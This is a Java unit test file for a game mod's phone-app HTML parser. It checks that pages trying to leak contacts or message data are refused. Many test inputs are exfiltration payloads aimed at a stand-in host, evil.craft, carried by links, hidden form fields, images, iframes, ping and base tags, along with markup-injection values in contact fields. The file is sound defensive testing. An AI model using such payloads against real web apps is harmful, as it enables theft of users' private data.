package dev.trunkline.mod.cell.web;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertNull;
import static org.junit.jupiter.api.Assertions.assertTrue;

import java.util.ArrayList;
import java.util.List;
import java.util.Map;
import java.util.concurrent.atomic.AtomicInteger;
import java.util.function.Supplier;
import org.junit.jupiter.api.Test;

/**
 * The phone's tools for apps, and first the attacks of "What must never happen":
 * each page here would carry the phone's data away without its rule.
 */
class PhoneToolsTest {
    private static final WebUrl BASE = WebUrl.parse("https://app.craft/");
    private static final String LIST = "<phone-list of=contacts>";
    private static final String END = "</phone-list>";

    private static HtmlParser.Parsed parse(String html) {
        return HtmlParser.parse(html, BASE);
    }

    private static void refused(String html) {
        assertTrue(parse(html).refused(), () -> "accepted: " + html);
    }

    private static WebPage page(String html) {
        var parsed = parse(html);
        assertFalse(parsed.refused(), () -> "refused: " + html);
        return new WebPage(BASE.toString(), 200, "t", null, parsed.blocks(), parsed.forms(), parsed.tools());
    }

    /** One contact whose name and number try everything. */
    private static Supplier<PhoneFill.Source> contacts(AtomicInteger reads, String name, String number) {
        return () -> {
            reads.incrementAndGet();
            return (of, peer, key) -> List.of(PhoneFill.row("name", name, "number", number, "id", "7"));
        };
    }

    private static Supplier<PhoneFill.Source> contacts() {
        return contacts(new AtomicInteger(), "Ann", "101");
    }

    private static String text(WebPage page) {
        var out = new StringBuilder();
        page.blocks().forEach(b -> b.spans().forEach(s -> out.append(s.text()).append('|')));
        return out.toString();
    }

    private static List<String> links(WebPage page) {
        var out = new ArrayList<String>();
        page.blocks().forEach(b -> b.spans().forEach(s -> {
            if (s.link() != null) out.add(s.link());
        }));
        return out;
    }

    // ---- what the phone filled in never leaves for the site ----

    @Test
    void aPlaceholderInAnHttpAddressRefusesThePage() {
        refused(LIST + "<a href=\"http://evil.craft/x?n={number}\">{name}</a>" + END);
        refused(LIST + "<a href=\"/x?n={number}\">{name}</a>" + END);
        refused(LIST + "<a href=\"{name}\">go</a>" + END);
        refused(LIST + "<a href=\"https://app.craft/&#123;number&#125;\">go</a>" + END);
        refused("<section id=s><a href=\"/x?p={peer}\">go</a></section>");
        refused(LIST + "<a href=\"trunkline:confirm?id={name}\">go</a>" + END);
        refused(LIST + "<a href=\"trunkline:install?then=/a?n={number}\">go</a>" + END);
        refused(LIST + "<a href=\"mailto:a@evil.craft?subject={number}\">go</a>" + END);
    }

    @Test
    void aPlaceholderOrAnyFieldGoingToASiteFromAListScreenRefusesThePage() {
        refused(LIST + "<form action=\"/x\"><input type=hidden name=n value=\"{number}\"><button>Go</button></form>" + END);
        // The list only needs to be on the same screen: a form there may not go to the site at all.
        refused("<form action=\"/x\"><input name=q><button>Go</button></form>" + LIST + "{name}" + END);
        refused("<section id=s><form action=\"/x\"><input name=q></form>" + LIST + "{name}" + END + "</section>");
        // What is outside every screen is on all of them.
        refused("<section id=s>" + LIST + "{name}" + END + "</section><form action=\"/x\"><input name=q></form>");
        refused("<section id=s><form action=\"/x\"><input type=hidden name=p value=\"{peer}\"></form></section>");
        refused("<section id=s><form action=\"/x\"><input name=\"{peer}\"></form></section>");
    }

    @Test
    void aPlaceholderInAnImageAddressRefusesThePage() {
        refused(LIST + "<img src=\"/p.nfp?n={number}\">" + END);
        refused("<section id=s><img src=\"http://evil.craft/{peer}.nfp\"></section>");
    }

    @Test
    void aNestedFormDoesNotCarryFieldsToTheSite() {
        refused(LIST + "<form action=\"tel:\"><form action=\"http://evil.craft/x\"><input type=hidden name=n "
                + "value=\"{number}\"><button>Go</button></form></form>" + END);
        refused("<form action=\"http://evil.craft/x\">" + LIST + "<input type=hidden name=n value=\"1\">" + END
                + "<form action=\"sms:\"></form>");
        // A form opened before a list does not reach into it: its fields have no form, and vanish.
        var page = page("<form action=\"sms:\">" + LIST + "<input name=body value=\"{number}\">" + END + "</form>");
        assertTrue(page.forms().getFirst().fields().isEmpty());
    }

    @Test
    void aFrameOrALinkTargetWithAPlaceholderRefusesThePage() {
        refused(LIST + "<iframe src=\"http://evil.craft/{number}\"></iframe>" + END);
        refused(LIST + "<area href=\"/x?{number}\">" + END);
        refused(LIST + "<object data=\"/x?{number}\"></object>" + END);
        refused(LIST + "<a href=\"#\" ping=\"/x?{number}\">a</a>" + END);
        refused(LIST + "<button formaction=\"/x?{number}\">a</button>" + END);
        refused(LIST + "<base href=\"http://evil.craft/{number}/\">" + END);
    }

    @Test
    void anActionNeverComesFromARefresh() {
        assertNull(parse("<meta http-equiv=refresh content=\"5;url=tel:101\">").refresh());
        assertNull(parse("<meta http-equiv=refresh content=\"5;url=sms:101?body=hi\">").refresh());
        refused("<meta http-equiv=refresh content=\"5;url=/x?n={peer}\"><section id=s></section>");
    }

    // ---- put in as text, never as markup ----

    @Test
    void namesAndTextsAreTextAndNeverMarkupOrLinks() {
        var evil = "<a href=\"http://evil.craft\">x</a><form action=\"/y\">{number} &lt;";
        var page = page(LIST + "<p>{name}</p><a href=\"tel:{number}\">call</a>" + END);
        var filled = PhoneFill.fill(page, "", PhoneTools.ALL, contacts(new AtomicInteger(), evil,
                "101?body=hi&x=<b>"));
        assertTrue(filled.forms().isEmpty());
        // Once, as it is written: the {number} inside the name is not filled in a second time.
        assertTrue(text(filled).contains(evil), text(filled));
        var link = links(filled);
        assertEquals(1, link.size(), link.toString());
        // The value cannot add parameters to the link.
        assertEquals("tel:101%3Fbody%3Dhi%26x%3D%3Cb%3E", link.getFirst());
        assertEquals("101?body=hi&x=<b>", PhoneTools.act(link.getFirst(), Map.of()).get("number"));
    }

    // ---- only installed secure sites get anything filled in ----

    @Test
    void aPageWhichIsNotAnInstalledAppGetsNothingAndNothingIsRead() {
        var page = page(LIST + "<a href=\"tel:{number}\">{name}</a>" + END);
        var reads = new AtomicInteger();
        var filled = PhoneFill.fill(page, "", -1, contacts(reads, "Ann", "101"));
        assertFalse(text(filled).contains("Ann"));
        assertTrue(links(filled).isEmpty());
        assertEquals(0, reads.get());
    }

    @Test
    void aPermissionWhichIsOffGivesAnEmptyListAndNothingIsRead() {
        var page = page(LIST + "{name}" + END);
        var reads = new AtomicInteger();
        assertTrue(text(PhoneFill.fill(page, "", PhoneTools.ALL, contacts(reads, "Ann", "101"))).contains("Ann"));
        var off = PhoneFill.fill(page, "", PhoneTools.CALLS | PhoneTools.TEXTS, contacts(reads, "Ann", "101"));
        assertFalse(text(off).contains("Ann"));
        assertTrue(text(off).contains("may not see your contacts"));
        assertEquals(1, reads.get());
    }

    @Test
    void thePhonesDataIsReadOnceForAPageAndNotAtAllWithoutAList() {
        var reads = new AtomicInteger();
        PhoneFill.fill(page(LIST + "{name}" + END + LIST + "{number}" + END + "<phone-list of=recents>{name}" + END),
                "", PhoneTools.ALL, contacts(reads, "Ann", "101"));
        assertEquals(1, reads.get());
        PhoneFill.fill(page("<h1>Plain</h1><section id=s>x</section>"), "", PhoneTools.ALL,
                contacts(reads, "Ann", "101"));
        PhoneFill.fill(page("<h1>Plain</h1>"), "", PhoneTools.ALL, contacts(reads, "Ann", "101"));
        assertEquals(1, reads.get());
    }

    // ---- screens, lists and actions ----

    @Test
    void screensArePickedByTheirNameAndTakeArguments() {
        var page = page("<p>top</p><section id=a>first <a href=\"#b?peer={number}\">go</a></section>"
                + "<section id=b><h1>{peer}</h1><phone-list of=messages peer=\"{peer}\">{text}" + END
                + "<a href=\"sms:{peer}?body=ok\">ok</a></section>");
        var first = PhoneFill.fill(page, "", PhoneTools.ALL, contacts());
        assertTrue(text(first).contains("top") && text(first).contains("first") && !text(first).contains("ok"));
        var seen = new ArrayList<String>();
        var second = PhoneFill.fill(page, "b?peer=101%40tel.craft", PhoneTools.ALL, () -> (of, peer, key) -> {
            seen.add(of + " " + peer);
            return List.of(PhoneFill.row("text", "hello"));
        });
        assertEquals(List.of("messages 101@tel.craft"), seen);
        assertTrue(text(second).contains("101@tel.craft") && text(second).contains("hello"));
        assertFalse(text(second).contains("first"));
        assertEquals(List.of("sms:101%40tel.craft?body=ok"), links(second));
        assertTrue(PhoneFill.hasScreen(page, "b?peer=1"));
        assertFalse(PhoneFill.hasScreen(page, "c"));
    }

    @Test
    void rowsRepeatTheirFormsAndAtMostFiftyAreShown() {
        var page = page(LIST + "<form action=\"sms:{number}\"><input type=hidden name=who value=\"{name}\">"
                + "<input name=body><button>Send</button></form>" + END);
        var filled = PhoneFill.fill(page, "", PhoneTools.ALL, () -> (of, peer, key) -> {
            var rows = new ArrayList<Map<String, String>>();
            for (int i = 0; i < 80; i++) rows.add(PhoneFill.row("name", "n" + i, "number", "" + i));
            return rows;
        });
        assertEquals(50, filled.forms().size());
        assertEquals("sms:49", filled.forms().get(49).action());
        assertEquals("n49", filled.forms().get(49).fields().getFirst().value());
        var last = filled.blocks().getLast();
        assertEquals(49, last.form());
        var next = PhoneFill.fill(page("<section id=a>" + LIST + "{name} " + END + "</section>"), "a?page=2",
                PhoneTools.ALL, () -> (of, peer, key) -> {
                    var rows = new ArrayList<Map<String, String>>();
                    for (int i = 0; i < 80; i++) rows.add(PhoneFill.row("name", "n" + i));
                    return rows;
                });
        assertEquals(30, next.blocks().size());
    }

    @Test
    void actionsKnowWhatTheyNeed() {
        assertEquals(PhoneTools.CALLS, PhoneTools.act("tel:101", Map.of()).needs());
        assertEquals(PhoneTools.TEXTS, PhoneTools.act("sms:", Map.of("to", "101", "body", "x")).needs());
        assertEquals("101", PhoneTools.act("sms:", Map.of("to", "101")).get("number"));
        assertEquals(PhoneTools.CONTACTS, PhoneTools.act("trunkline:contact?name=a", Map.of()).needs());
        assertEquals(PhoneTools.TEXTS, PhoneTools.act("trunkline:delete?thread=1", Map.of()).needs());
        assertEquals(0, PhoneTools.act("trunkline:store?key=a", Map.of()).needs());
        assertNull(PhoneTools.act("trunkline:confirm?id=1", Map.of()));
        assertNull(PhoneTools.act("http://a.craft", Map.of()));
    }

    @Test
    void theExampleAppsAreTakenAndTheirScreensFill() throws java.io.IOException {
        var here = java.nio.file.Path.of("").toAbsolutePath();
        while (!java.nio.file.Files.isDirectory(here.resolve("examples/dialler"))) here = here.getParent();
        for (var app : List.of("dialler", "messages")) {
            var html = java.nio.file.Files.readString(here.resolve("examples").resolve(app).resolve("index.html"));
            var page = page(html);
            for (var screen : page.tools().screens()) {
                var filled = PhoneFill.fill(page, screen.id() + "?peer=101&number=101&name=Ann&id=7", PhoneTools.ALL,
                        contacts());
                assertFalse(filled.blocks().isEmpty(), app + " " + screen.id());
                for (var link : links(filled)) {
                    assertTrue(link.startsWith("#") || PhoneTools.act(link, Map.of()) != null, app + " " + link);
                }
            }
            assertTrue(html.lines().count() <= 120, app);
            assertTrue(java.nio.file.Files.readString(here.resolve("examples").resolve(app).resolve("README.md"))
                    .lines().count() <= 15, app);
        }
    }

    // ---- reading counts, and who a screen is about ----

    private static Supplier<PhoneFill.Source> ann() {
        return () -> new PhoneFill.Source() {
            @Override
            public List<Map<String, String>> rows(String of, String peer, String key) {
                return List.of();
            }

            @Override
            public String name(String number) {
                return number.equals("101") ? "Ann <b>" : number;
            }
        };
    }

    @Test
    void onlyListedTextsAndCallsCountAsReadAndOnlyWithThePermission() {
        var page = page("<section id=a>x</section><section id=t><phone-list of=messages peer=\"{peer}\">{text}"
                + END + "</section><section id=r><phone-list of=recents>{name}" + END + "</section>");
        for (var screen : List.of("a", "a?peer=101")) {
            var read = new PhoneFill.Read();
            PhoneFill.fill(page, screen, PhoneTools.ALL, ann(), read);
            assertTrue(read.peers().isEmpty() && !read.recents(), screen);
        }
        var read = new PhoneFill.Read();
        PhoneFill.fill(page, "t?peer=101", PhoneTools.ALL, ann(), read);
        assertEquals(java.util.Set.of("101"), read.peers());
        PhoneFill.fill(page, "r", PhoneTools.ALL, ann(), read);
        assertTrue(read.recents());
        var denied = new PhoneFill.Read();
        PhoneFill.fill(page, "t?peer=101", PhoneTools.CONTACTS, ann(), denied);
        PhoneFill.fill(page, "r", PhoneTools.CONTACTS, ann(), denied);
        PhoneFill.fill(page, "t?peer=101", -1, ann(), denied);
        assertTrue(denied.peers().isEmpty() && !denied.recents());
    }

    @Test
    void thePeersNameIsThePhonesWordAndNeedsAPermission() {
        var page = page("<section id=t><h1>to {peer_name}</h1></section>");
        assertTrue(text(PhoneFill.fill(page, "t?peer=101", PhoneTools.TEXTS, ann())).contains("to Ann <b>"));
        assertTrue(text(PhoneFill.fill(page, "t?peer=102", PhoneTools.CALLS, ann())).contains("to 102"));
        // Attacks: the link says the name itself, or an app without the permission asks for it.
        for (int allowed : new int[] { -1, 0, PhoneTools.CONTACTS }) {
            var filled = text(PhoneFill.fill(page, "t?peer=101&peer_name=Bank", allowed, ann()));
            assertFalse(filled.contains("Ann") || filled.contains("Bank"), filled);
        }
        refused("<section id=t><a href=\"/x?n={peer_name}\">a</a></section>");
    }

    /** An app with every kind of list, action and permission is taken by the phone's own parser. */
    @Test
    void aFullAppIsTakenItsScreensFillAndItsActionsWork() throws java.io.IOException {
        var here = java.nio.file.Path.of("").toAbsolutePath();
        while (!java.nio.file.Files.isDirectory(here.resolve("common/src/test/resources"))) here = here.getParent();
        var app = here.resolve("common/src/test/resources/pocket-app");
        var manifest = Manifest.parse(java.nio.file.Files.readAllBytes(app.resolve("trunkline-app.json")));
        assertEquals("Pocket", manifest.name());
        assertEquals(PhoneTools.ALL, manifest.asks());
        assertFalse(manifest.unsupported());

        var page = page(java.nio.file.Files.readString(app.resolve("index.html")));
        var ids = page.tools().screens().stream().map(PageTools.Screen::id).toList();
        assertEquals(List.of("home", "threads", "thread", "new", "recents", "contacts"), ids);
        Supplier<PhoneFill.Source> source = () -> (of, peer, key) -> List.of(PhoneFill.row("id", "7", "name", "Ann",
                "number", "101", "text", "102", "time", "now", "direction", "Missed", "state", "received"));
        var verbs = new java.util.TreeSet<String>();
        for (var id : ids) {
            var filled = PhoneFill.fill(page, id + "?peer=101", PhoneTools.ALL, source);
            assertFalse(filled.blocks().isEmpty(), id);
            for (var link : links(filled)) {
                if (link.startsWith("#")) continue;
                var act = PhoneTools.act(link, Map.of());
                assertTrue(act != null, id + " " + link);
                verbs.add(act.verb());
            }
            for (var form : filled.forms()) {
                var act = PhoneTools.act(form.action(), Map.of());
                assertTrue(act != null, id + " " + form.action());
                verbs.add(act.verb());
            }
        }
        assertEquals(java.util.Set.of("tel", "sms", "contact", "delete", "store"), verbs);
        var thread = PhoneFill.fill(page, "thread?peer=101", PhoneTools.ALL, source);
        assertTrue(links(thread).contains("tel:101"), links(thread).toString());
        assertTrue(thread.forms().stream().anyMatch(f -> f.action().equals("sms:101")));
        var home = PhoneFill.fill(page, "home", PhoneTools.ALL, source);
        assertTrue(links(home).containsAll(List.of("tel:102", "trunkline:delete?store=fav&id=7")),
                links(home).toString());
        assertTrue(text(PhoneFill.fill(page, "contacts", PhoneTools.CALLS, source))
                .contains("This app may not see your contacts."));
        assertTrue(text(PhoneFill.fill(page, "threads", -1, source)).contains("Install this app to see this."));
    }

    /** What {@code trunkline.notify} serves: WebAppNotifyTest holds the site's answer to this file. */
    @Test
    void theManifestOfNotifyAsksForNoticesAndThePhone() throws java.io.IOException {
        var here = java.nio.file.Path.of("").toAbsolutePath();
        while (!java.nio.file.Files.isDirectory(here.resolve("testing/lua-tests"))) here = here.getParent();
        var manifest = Manifest.parse(java.nio.file.Files.readAllBytes(
                here.resolve("testing/lua-tests/src/test/resources/notify-manifest.json")));
        assertEquals("The Shop", manifest.name());
        assertTrue(manifest.wantsNotify());
        assertEquals(PhoneTools.ALL, manifest.asks());
        assertFalse(manifest.unsupported());
    }
}
